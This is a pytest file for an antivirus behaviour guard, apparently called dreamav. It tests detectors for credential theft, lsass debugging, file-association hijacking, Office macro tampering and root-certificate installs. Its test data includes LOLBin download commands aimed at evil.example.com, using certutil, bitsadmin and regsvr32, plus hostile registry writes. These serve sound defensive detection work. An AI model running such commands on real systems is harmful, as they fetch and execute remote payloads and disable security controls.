from __future__ import annotations

from typing import Any

import pytest

from dreamav.api_guard import (
    API_OPERATIONS,
    DETECTORS,
    ApiBehaviorGuard,
    normalize_api_call,
)
from dreamav.guard.api_defense import ApiDefenseManager

NEW_DETECTORS = (
    "credential_store_abuse",
    "debug_attach_abuse",
    "file_assoc_hijack_abuse",
    "office_macro_abuse",
    "lolbin_command_abuse",
    "root_cert_install_abuse",
)


def _available_backends() -> list[str]:
    backends = ["python"]
    try:
        guard = ApiBehaviorGuard(backend="rust")
    except Exception:  # noqa: BLE001
        return backends
    assert guard.backend == "rust"
    guard.close()
    backends.append("rust")
    return backends


BACKENDS = _available_backends()


def _ev(api: str, **extra: Any) -> dict[str, Any]:
    event: dict[str, Any] = {
        "api": api,
        "pid": 1000,
        "create_time": 10,
        "image": r"C:\Users\Public\dropper.exe",
        "target_pid": 0,
        "synchronous": True,
    }
    event.update(extra)
    return event


def _hits(result: dict[str, Any], detector: str | None = None) -> list[dict[str, Any]]:
    rows = list(result.get("findings") or [])
    if detector is not None:
        rows = [row for row in rows if row.get("detector") == detector]
    return rows


def _manager(**policy: Any) -> ApiDefenseManager:
    base = {"kernel_guard_enabled": False, "builtin_api_rules": False}
    base.update(policy)
    return ApiDefenseManager(base)


def _manager_hits(result: dict[str, Any], detector: str | None = None) -> list[dict[str, Any]]:
    rows = list((result.get("assessment") or {}).get("findings") or [])
    if detector is not None:
        rows = [row for row in rows if row.get("detector") == detector]
    return rows


def test_new_detector_and_manager_defaults():
    for name in NEW_DETECTORS:
        assert name in DETECTORS
    for operation in ("credential_query", "debug_attach"):
        assert operation in API_OPERATIONS
    for backend in BACKENDS:
        guard = ApiBehaviorGuard(backend=backend)
        policy = guard.policy()
        assert all(name in policy["detectors"] for name in NEW_DETECTORS)
        counts = guard.status()["stats"]["detector_counts"]
        assert all(name in counts for name in NEW_DETECTORS)
        guard.close()
    manager = _manager()
    status = manager.status()
    assert status["block_detectors"] == []
    assert status["stats"]["block_detector_blocks"] == 0
    for bad in ("no_such_detector", ["office_spawn_abuse", "nope"], [1], [""],
                ["x"] * 0 + ["office_spawn_abuse"] * 65, {"a": 1}):
        with pytest.raises(ValueError):
            manager.configure({"block_detectors": bad})
    with pytest.raises(ValueError):
        manager.configure({"block_detectors": ["office_spawn_abuse"] * 65})
    updated = manager.configure({
        "block_detectors": ["office_spawn_abuse", "kill_chain_correlation",
                            "office_spawn_abuse"],
    })
    assert updated["block_detectors"] == ["office_spawn_abuse", "kill_chain_correlation"]
    updated = manager.configure({"block_detectors": "credential_store_abuse"})
    assert updated["block_detectors"] == ["credential_store_abuse"]
    updated = manager.configure({"block_detectors": []})
    assert updated["block_detectors"] == []


@pytest.mark.parametrize(
    ("api", "operation", "name", "family"),
    [
        ("CredReadW", "credential_query", "CredReadW", "credential"),
        ("CredReadA", "credential_query", "CredReadA", "credential"),
        ("CredEnumerateW", "credential_query", "CredEnumerateW", "credential"),
        ("CredEnumerateA", "credential_query", "CredEnumerateA", "credential"),
        ("CredWriteW", "credential_query", "CredWriteW", "credential"),
        ("CredWriteA", "credential_query", "CredWriteA", "credential"),
        ("CredDeleteW", "credential_query", "CredDeleteW", "credential"),
        ("CredDeleteA", "credential_query", "CredDeleteA", "credential"),
        ("DebugActiveProcess", "debug_attach", "DebugActiveProcess", "process"),
        ("NtDebugActiveProcess", "debug_attach", "NtDebugActiveProcess", "process"),
        ("ZwDebugActiveProcess", "debug_attach", "NtDebugActiveProcess", "process"),
    ],
)
def test_new_api_normalization(api: str, operation: str, name: str, family: str):
    context = normalize_api_call(_ev(api))
    assert context["api"]["name"] == name
    assert context["api"]["operation"] == operation
    assert context["api"]["family"] == family


@pytest.mark.parametrize("backend", BACKENDS)
@pytest.mark.parametrize(
    ("image", "api", "severity"),
    [
        (r"C:\Users\Public\stealer.exe", "CredReadW", "critical"),
        (r"C:\Tools\cred.exe", "CredEnumerateW", "high"),
        (r"C:\Users\Public\stealer.exe", "CredDeleteW", "critical"),
        (r"C:\Program Files\Vendor\app.exe", "CredReadW", None),
        (r"C:\Windows\System32\svchost.exe", "CredWriteW", None),
    ],
)
def test_credential_store_abuse(backend: str, image: str, api: str,
                                severity: str | None):
    guard = ApiBehaviorGuard(backend=backend)
    result = guard.ingest(_ev(api, image=image), now=10.0)
    hits = _hits(result, "credential_store_abuse")
    if severity is None:
        assert hits == []
    else:
        assert len(hits) == 1
        assert hits[0]["severity"] == severity
        assert hits[0]["score"] == (94.0 if severity == "critical" else 86.0)
        assert hits[0]["title"] == "Windows 凭据管理器访问"
        assert "Windows 凭据管理器" in hits[0]["reason"]
    guard.close()


@pytest.mark.parametrize("backend", BACKENDS)
@pytest.mark.parametrize(
    ("image", "api", "target_image", "severity", "score", "title"),
    [
        (r"C:\Tools\dbg.exe", "DebugActiveProcess", r"C:\Windows\System32\lsass.exe",
         "critical", 95.0, "敏感进程调试附加"),
        (r"C:\Tools\dbg.exe", "NtDebugActiveProcess",
         r"C:\Program Files\Google\Chrome\Application\chrome.exe",
         "high", 86.0, "浏览器进程调试附加"),
        (r"C:\Users\Public\dbg.exe", "DebugActiveProcess",
         r"C:\Windows\System32\msedge.exe", "critical", 94.0, "浏览器进程调试附加"),
        (r"C:\Users\Public\dbg.exe", "DebugActiveProcess",
         r"C:\Windows\System32\notepad.exe", "high", 86.0, "可疑进程调试附加"),
        (r"C:\Program Files\Debugger\dbg.exe", "DebugActiveProcess",
         r"C:\Windows\System32\notepad.exe", None, 0.0, ""),
    ],
)
def test_debug_attach_abuse(backend: str, image: str, api: str, target_image: str,
                            severity: str | None, score: float, title: str):
    guard = ApiBehaviorGuard(backend=backend)
    result = guard.ingest(_ev(api, image=image, target_pid=2000,
                              target_image=target_image), now=10.0)
    hits = _hits(result, "debug_attach_abuse")
    if severity is None:
        assert hits == []
    else:
        assert len(hits) == 1
        assert hits[0]["severity"] == severity
        assert hits[0]["score"] == score
        assert hits[0]["title"] == title
        assert "附加调试器" in hits[0]["reason"]
    guard.close()


@pytest.mark.parametrize("backend", BACKENDS)
@pytest.mark.parametrize(
    ("caller", "path", "value_name", "data", "severity"),
    [
        (r"C:\Users\Public\dropper.exe",
         r"HKCU\Software\Classes\.txt\shell\open\command", "",
         r'"C:\Users\Public\p.exe" "%1"', "critical"),
        (r"C:\Tools\cfg.exe",
         r"HKLM\Software\Classes\txtfile\shell\open\command", "(Default)",
         "powershell -File C:\\Users\\Public\\x.ps1", "critical"),
        (r"C:\Tools\cfg.exe",
         r"HKCU\Software\Classes\.docx\shell\open\command", "",
         r"cmd.exe /c C:\ProgramData\App\viewer.exe \"%1\"", "critical"),
        (r"C:\Tools\cfg.exe",
         r"HKCU\Software\Classes\.docx\shell\open\command", "",
         r'"C:\ProgramData\App\viewer.exe" "%1"', "high"),
        (r"C:\Tools\cfg.exe",
         r"HKCU\Software\Classes\.txt\shell\open\command", "",
         r'"%SystemRoot%\system32\NOTEPAD.EXE" "%1"', None),
        (r"C:\Users\Public\dropper.exe",
         r"HKCU\Software\Classes\.txt\shell\open\command", "OtherName",
         r'"C:\Users\Public\p.exe" "%1"', None),
        (r"C:\Users\Public\dropper.exe",
         r"HKCU\Software\Classes\.foo\shell\open\command", "",
         r'"C:\Users\Public\p.exe" "%1"', None),
        (r"C:\Users\Public\dropper.exe",
         r"HKCU\Software\Classes\Applications\evil.exe\shell\open\command", "",
         r'"C:\Users\Public\p.exe" "%1"', None),
    ],
)
def test_file_assoc_hijack_abuse(backend: str, caller: str, path: str,
                                 value_name: str, data: str, severity: str | None):
    guard = ApiBehaviorGuard(backend=backend)
    result = guard.ingest(_ev("RegSetValueExW", image=caller, registry_path=path,
                              value_name=value_name, value_data=data), now=10.0)
    hits = _hits(result, "file_assoc_hijack_abuse")
    if severity is None:
        assert hits == []
    else:
        assert len(hits) == 1
        assert hits[0]["severity"] == severity
        assert hits[0]["score"] == (94.0 if severity == "critical" else 86.0)
        assert hits[0]["title"] == "文件关联/打开命令劫持"
        assert "文件关联" in hits[0]["reason"]
    guard.close()


@pytest.mark.parametrize("backend", BACKENDS)
@pytest.mark.parametrize(
    ("caller", "path", "value_name", "data", "severity"),
    [
        (r"C:\Tools\cfg.exe",
         r"HKCU\Software\Microsoft\Office\16.0\Word\Security",
         "VBAWarnings", "1", "critical"),
        (r"C:\Tools\cfg.exe",
         r"HKCU\Software\Microsoft\Office\16.0\Word\Security",
         "BlockContentExecutionFromInternet", "0", "critical"),
        (r"C:\Tools\cfg.exe",
         r"HKCU\Software\Microsoft\Office\16.0\Excel\Security",
         "AccessVBOM", "1", "high"),
        (r"C:\Users\Public\dropper.exe",
         r"HKCU\Software\Microsoft\Office\16.0\Excel\Security",
         "AccessVBOM", "true", "critical"),
        (r"C:\Users\Public\dropper.exe",
         r"HKCU\Software\Microsoft\Office\16.0\Word\Security\Trusted Locations\Location0",
         "Path", r"C:\Users\Public\docs", "critical"),
        (r"C:\Tools\cfg.exe",
         r"HKCU\Software\Microsoft\Office\16.0\Word\Security\Trusted Locations\Location1",
         "Path", r"\\fileserver\share\macros", "critical"),
        (r"C:\Tools\cfg.exe",
         r"HKCU\Software\Microsoft\Office\16.0\Word\Security",
         "VBAWarnings", "4", None),
        (r"C:\Tools\cfg.exe",
         r"HKCU\Software\Microsoft\Office\16.0\Word\Security\Trusted Locations\Location0",
         "Path", r"C:\Program Files\Vendor\templates", None),
        (r"C:\Users\Public\dropper.exe",
         r"HKCU\Software\Vendor\App\Security", "VBAWarnings", "1", None),
    ],
)
def test_office_macro_abuse(backend: str, caller: str, path: str, value_name: str,
                            data: str, severity: str | None):
    guard = ApiBehaviorGuard(backend=backend)
    result = guard.ingest(_ev("RegSetValueExW", image=caller, registry_path=path,
                              value_name=value_name, value_data=data), now=10.0)
    hits = _hits(result, "office_macro_abuse")
    if severity is None:
        assert hits == []
    else:
        assert len(hits) == 1
        assert hits[0]["severity"] == severity
        assert hits[0]["score"] == (94.0 if severity == "critical" else 86.0)
        assert hits[0]["title"] == "Office 宏安全/受信任位置篡改"
        assert "Office" in hits[0]["reason"]
    guard.close()


@pytest.mark.parametrize("backend", BACKENDS)
@pytest.mark.parametrize(
    ("command_line", "severity"),
    [
        (r"certutil -urlcache -f http://evil.example.com/a.exe C:\out\a.exe", "high"),
        (r"bitsadmin /transfer job http://evil.example.com/a.exe C:\out\a.exe", "high"),
        (r"mshta javascript:alert(1)", "critical"),
        (r"regsvr32 /s /n /u /i:http://evil.example.com/x.sct scrobj.dll", "critical"),
        (r"rundll32 url.dll,FileProtocolHandler http://evil.example.com", "high"),
        (r"certutil -urlcache -f http://evil.example.com/a.exe C:\Users\Public\a.exe",
         "critical"),
        (r"certutil -hashfile C:\Windows\System32\kernel32.dll SHA256", None),
        (r"bitsadmin /list /allusers", None),
        (r"mshta about:blank", None),
    ],
)
def test_lolbin_command_abuse(backend: str, command_line: str, severity: str | None):
    guard = ApiBehaviorGuard(backend=backend)
    result = guard.ingest(_ev("CreateProcessW", image=r"C:\Windows\System32\cmd.exe",
                              command_line=command_line), now=10.0)
    hits = _hits(result, "lolbin_command_abuse")
    if severity is None:
        assert hits == []
    else:
        assert len(hits) == 1
        assert hits[0]["severity"] == severity
        assert hits[0]["score"] == (94.0 if severity == "critical" else 86.0)
        assert hits[0]["title"] == "LOLBin 下载/脚本执行命令行"
        assert "LOLBin" in hits[0]["reason"]
    guard.close()


@pytest.mark.parametrize("backend", BACKENDS)
@pytest.mark.parametrize(
    ("caller", "path", "finite", "severity"),
    [
        (r"C:\Users\Public\dropper.exe",
         r"HKLM\SOFTWARE\Microsoft\SystemCertificates\Root\Certificates\ABC123",
         True, "critical"),
        (r"C:\Tools\certinst.exe",
         r"HKCU\Software\Microsoft\SystemCertificates\Root\Certificates\ABC123",
         True, "high"),
        (r"C:\Users\Public\dropper.exe",
         r"HKLM\SOFTWARE\Microsoft\SystemCertificates\Root\ProtectedRoots",
         True, "critical"),
        (r"C:\Windows\System32\svchost.exe",
         r"HKLM\SOFTWARE\Microsoft\SystemCertificates\Root\Certificates\ABC123",
         False, None),
        (r"C:\Program Files\Vendor\app.exe",
         r"HKLM\SOFTWARE\Microsoft\SystemCertificates\Root\Certificates\ABC123",
         False, None),
        (r"C:\Users\Public\dropper.exe",
         r"HKCU\Software\Vendor\Root\Certificates\ABC123", False, None),
    ],
)
def test_root_cert_install_abuse(backend: str, caller: str, path: str,
                                 finite: bool, severity: str | None):
    guard = ApiBehaviorGuard(backend=backend)
    result = guard.ingest(_ev("RegSetValueExW", image=caller, registry_path=path,
                              value_name="Blob", value_data="deadbeef"), now=10.0)
    hits = _hits(result, "root_cert_install_abuse")
    if severity is None:
        assert hits == []
    else:
        assert len(hits) == 1
        assert hits[0]["severity"] == severity
        assert hits[0]["score"] == (94.0 if severity == "critical" else 86.0)
        assert hits[0]["title"] == "根证书存储写入/安装"
        assert "根证书" in hits[0]["reason"]
    guard.close()


@pytest.mark.parametrize("backend", BACKENDS)
def test_parity_fields_for_new_detectors(backend: str):
    guard = ApiBehaviorGuard(backend=backend)
    cases = [
        _ev("CredReadW"),
        _ev("DebugActiveProcess", target_pid=2000,
            target_image=r"C:\Windows\System32\lsass.exe"),
        _ev("RegSetValueExW", image=r"C:\Users\Public\dropper.exe",
            registry_path=r"HKCU\Software\Classes\.txt\shell\open\command",
            value_name="", value_data=r'"C:\Users\Public\p.exe" "%1"'),
        _ev("RegSetValueExW", image=r"C:\Tools\cfg.exe",
            registry_path=r"HKCU\Software\Microsoft\Office\16.0\Word\Security",
            value_name="VBAWarnings", value_data="1"),
        _ev("CreateProcessW", image=r"C:\Windows\System32\cmd.exe",
            command_line=r"mshta javascript:alert(1)"),
        _ev("RegSetValueExW", image=r"C:\Users\Public\dropper.exe",
            registry_path=r"HKLM\SOFTWARE\Microsoft\SystemCertificates\Root\Certificates\ABC",
            value_name="Blob", value_data="deadbeef"),
    ]
    expected = {
        "credential_store_abuse": (94.0, "critical", "Windows 凭据管理器访问"),
        "debug_attach_abuse": (95.0, "critical", "敏感进程调试附加"),
        "file_assoc_hijack_abuse": (94.0, "critical", "文件关联/打开命令劫持"),
        "office_macro_abuse": (94.0, "critical", "Office 宏安全/受信任位置篡改"),
        "lolbin_command_abuse": (94.0, "critical", "LOLBin 下载/脚本执行命令行"),
        "root_cert_install_abuse": (94.0, "critical", "根证书存储写入/安装"),
    }
    for raw in cases:
        result = guard.ingest(raw, now=10.0)
        for hit in result["findings"]:
            name = hit["detector"]
            assert name in expected, name
            score, severity, title = expected[name]
            assert hit["score"] == score
            assert hit["severity"] == severity
            assert hit["title"] == title
            assert hit["reason"]
    guard.close()


def test_manager_block_detectors_selective_block_in_monitor_mode():
    manager = _manager(mode="monitor", cooldown_s=0.0)
    office_event = _ev(
        "CreateProcessW",
        image=r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE",
        command_line=r"cmd.exe /c calc.exe")
    default_result = manager.ingest_event(office_event, now=10.0)
    assert _manager_hits(default_result, "office_spawn_abuse")
    assert default_result["decision"]["action"] == "alert"
    manager.configure({"block_detectors": ["office_spawn_abuse"]})
    assert manager.status()["block_detectors"] == ["office_spawn_abuse"]
    blocked = manager.ingest_event(office_event, now=11.0)
    assert _manager_hits(blocked, "office_spawn_abuse")
    decision = blocked["decision"]
    assert decision["action"] == "block"
    assert decision["detector"] == "office_spawn_abuse"
    assert decision["block"] is True
    assert decision["enforce"] is True
    assert manager.status()["stats"]["block_detector_blocks"] == 1
    # 非目标检测器不升级。
    wmi = manager.ingest_event(_ev(
        "CreateProcessW", image=r"C:\Windows\System32\cmd.exe",
        command_line=r"wmic process call create calc.exe"), now=12.0)
    assert _manager_hits(wmi, "wmi_abuse")
    assert wmi["decision"]["action"] == "alert"
    assert manager.status()["stats"]["block_detector_blocks"] == 1
    # 异步事件不应用定向阻断。
    async_result = manager.ingest_event(_ev(
        "CreateProcessW", synchronous=False,
        image=r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE",
        command_line=r"cmd.exe /c calc.exe"), now=13.0)
    assert _manager_hits(async_result, "office_spawn_abuse")
    assert async_result["decision"]["action"] == "alert"
    assert manager.status()["stats"]["block_detector_blocks"] == 1


def test_manager_block_detectors_chain_and_reset():
    manager = _manager(mode="monitor", kill_chain_threshold=2,
                       kill_chain_window_s=60.0, cooldown_s=0.0,
                       block_detectors=["kill_chain_correlation"])
    manager.ingest_event(_ev(
        "CreateProcessW",
        image=r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE",
        command_line=r"cmd.exe /c calc.exe"), now=10.0)
    result = manager.ingest_event(_ev(
        "CreateProcessW", image=r"C:\Windows\System32\cmd.exe",
        command_line=r"wmic process call create calc.exe"), now=11.0)
    chain = _manager_hits(result, "kill_chain_correlation")
    assert len(chain) == 1
    assert result["decision"]["action"] == "block"
    assert result["decision"]["detector"] == "kill_chain_correlation"
    stats = manager.status()["stats"]
    assert stats["kill_chain_blocks"] == 0
    assert stats["block_detector_blocks"] == 1
    manager.reset()
    assert manager.status()["stats"]["block_detector_blocks"] == 0
    assert manager.status()["block_detectors"] == ["kill_chain_correlation"]
    manager.configure({"block_detectors": []})
    assert manager.status()["block_detectors"] == []
    result2 = manager.ingest_event(_ev(
        "CreateProcessW",
        image=r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE",
        command_line=r"cmd.exe /c calc.exe"), now=20.0)
    assert result2["decision"]["action"] == "alert"
